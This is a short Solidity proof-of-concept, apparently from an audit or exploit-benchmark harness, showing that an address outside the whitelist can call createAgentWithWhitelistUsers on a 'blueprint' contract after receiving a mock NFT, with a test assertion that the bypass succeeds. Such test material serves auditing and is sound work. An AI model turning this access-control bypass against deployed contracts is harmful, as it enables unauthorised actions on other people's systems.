// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_583_L08_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address attacker = address(0xBEEF);
        _attacker(attacker);

        // Normal admin setup: configure NFT contract and give attacker an NFT
        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, 1);

        // Attacker is NOT whitelisted; attempt forbidden agent creation
        bytes memory data = abi.encodeWithSelector(
            blueprint.createAgentWithWhitelistUsers.selector,
            projectId,
            "proposal",
            address(0),
            "url",
            1
        );

        vm.prank(attacker);
        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");
    }
}
